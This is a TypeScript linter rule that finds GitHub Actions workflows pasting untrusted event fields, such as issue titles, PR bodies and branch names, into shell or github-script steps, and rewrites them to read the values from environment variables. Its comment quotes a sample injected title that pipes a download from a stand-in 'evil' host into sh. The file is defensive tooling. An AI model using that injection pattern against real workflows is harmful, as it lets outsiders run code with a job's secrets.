import { type YAMLMap, isMap } from "yaml";
import type { Edit, Rule, SourceFile } from "../../types.js";
import { finding, lineAt, snippet } from "../util.js";
import { type Step, columnAt, get, isWorkflowOrAction, pair, steps, text, yamlDoc } from "./workflow.js";

// Event fields an outside contributor controls (GitHub Security Lab's list). Expanded straight into a shell,
// a title like `"; curl evil | sh #` runs as code with the job's secrets.
const UNTRUSTED = new RegExp(
  [
    /github\.event\.(issue|pull_request|discussion)\.(title|body)/.source,
    /github\.event\.(comment|review|review_comment|discussion_comment)\.body/.source,
    /github\.event\.pages\.[\w*[\]]+\.page_name/.source,
    /github\.event\.commits\.[\w*[\]]+\.(message|author\.(email|name))/.source,
    /github\.event\.head_commit\.(message|author\.(email|name))/.source,
    /github\.event\.pull_request\.head\.(ref|label|repo\.default_branch)/.source,
    /github\.head_ref/.source,
    /github\.event\.workflow_run\.(head_branch|head_commit\.(message|author\.(email|name))|display_title)/.source,
  ].join("|"),
);
const EXPRESSION = /\$\{\{\s*([^}]*?)\s*\}\}/g;

/**
 * How to reference $NAME at `offset` so the shell expands it as one word: inside "…" just ${NAME},
 * inside '…' close the quote around "$NAME", elsewhere "$NAME". Quotes are counted on the line so far.
 */
function shellRef(text: string, offset: number, name: string): string {
  const before = text.slice(text.lastIndexOf("\n", offset - 1) + 1, offset).replace(/\\["']/g, "");
  let quote: string | null = null;
  for (const c of before) if (c === '"' || c === "'") quote = quote === c ? null : (quote ?? c);
  return quote === '"' ? `\${${name}}` : quote === "'" ? `'"$${name}"'` : `"$${name}"`;
}

interface Injection {
  step: Step;
  /** Where the code lives: `run` (shell) or github-script `with.script` (JavaScript). */
  kind: "shell" | "script";
  start: number;
  end: number;
  expr: string;
}

function injections(file: SourceFile): Injection[] {
  const doc = yamlDoc(file);
  if (!doc) return [];
  return steps(doc).flatMap((step) => {
    const run = get(step.node, "run");
    const script = /^actions\/github-script@/.test(text(get(step.node, "uses"))) ? get(get(step.node, "with"), "script") : undefined;
    return ([[run, "shell"], [script, "script"]] as const).flatMap(([node, kind]) => {
      const range = (node as { range?: [number, number, number] } | undefined)?.range;
      if (!range) return [];
      // Search the raw source of the scalar, so offsets are exact for plain, quoted and block scalars.
      const raw = file.text.slice(range[0], range[1]);
      return [...raw.matchAll(EXPRESSION)]
        .filter((m) => UNTRUSTED.test(m[1]))
        .map((m) => ({ step, kind, start: range[0] + m.index, end: range[0] + m.index + m[0].length, expr: m[1] }));
    });
  });
}

export const scriptInjection: Rule = {
  id: "M3-SCRIPT-INJECTION",
  module: "actions",
  severity: "high",
  appliesTo: isWorkflowOrAction,
  detect(file) {
    const seen = new Set<number>();
    return injections(file).flatMap((inj) => {
      const line = lineAt(file.text, inj.start);
      if (seen.has(line)) return [];
      seen.add(line);
      return [finding(this, file, line, snippet(file.lines[line - 1], file.lines[line - 1].indexOf("${{")),
        `\${{ ${inj.expr} }} is pasted into ${inj.kind === "shell" ? "a shell script" : "a github-script"} before it runs; whoever writes that text can run commands with this job's secrets.`)];
    });
  },
  fix(file) {
    const out: Edit[] = [];
    const byStep = new Map<YAMLMap, Injection[]>();
    for (const inj of injections(file)) byStep.set(inj.step.node, [...(byStep.get(inj.step.node) ?? []), inj]);
    for (const [step, list] of byStep) {
      const envNode = get(step, "env");
      if (envNode !== undefined && !(isMap(envNode) && !(envNode as YAMLMap).flow)) continue; // flow/odd env: leave it to a human
      const taken = new Set(isMap(envNode) ? envNode.items.map((p) => text(p.key)) : []);
      const names = new Map<string, string>();
      for (const { expr } of list) {
        if (names.has(expr)) continue;
        const base = expr.split(".").slice(-2).join("_").replace(/[^A-Za-z0-9]+/g, "_").toUpperCase().replace(/^_+|_+$/g, "");
        let name = base || "UNTRUSTED";
        for (let n = 2; taken.has(name); n++) name = `${base}_${n}`;
        taken.add(name);
        names.set(expr, name);
      }
      // The script reads the value from the environment: data, never re-parsed as code.
      for (const inj of list) {
        const name = names.get(inj.expr)!;
        const quoted = /["'`]/.test(file.text[inj.start - 1] ?? "") && file.text[inj.start - 1] === file.text[inj.end];
        if (inj.kind === "shell") out.push({ start: inj.start, end: inj.end, text: shellRef(file.text, inj.start, name) });
        else out.push(quoted ? { start: inj.start - 1, end: inj.end + 1, text: `process.env.${name}` } : { start: inj.start, end: inj.end, text: `process.env.${name}` });
      }
      const lines = [...names].map(([expr, name]) => `${name}: \${{ ${expr} }}`);
      const envPair = pair(step, "env");
      if (envPair && isMap(envNode) && envNode.items.length) {
        const first = envNode.items[0].key as { range?: [number, number, number] };
        const indent = " ".repeat(columnAt(file.text, first.range![0]));
        const at = file.text.indexOf("\n", (envPair.key as { range: [number, number, number] }).range[0]) + 1;
        out.push({ start: at, end: at, text: lines.map((l) => `${indent}${l}\n`).join("") });
      } else {
        // No env yet: add one as a sibling key right after the step's first key's line block (after `run`'s value).
        const anchor = pair(step, "run") ?? step.items[0];
        const keyStart = (anchor.key as { range: [number, number, number] }).range[0];
        const indent = " ".repeat(columnAt(file.text, keyStart));
        const valueEnd = (anchor.value as { range?: [number, number, number] })?.range?.[1] ?? keyStart;
        let at = file.text[valueEnd - 1] === "\n" ? valueEnd : file.text.indexOf("\n", valueEnd) + 1;
        const prefix = at === 0 ? "\n" : "";
        if (at === 0) at = file.text.length;
        out.push({ start: at, end: at, text: `${prefix}${indent}env:\n${lines.map((l) => `${indent}  ${l}\n`).join("")}` });
      }
    }
    return out;
  },
};
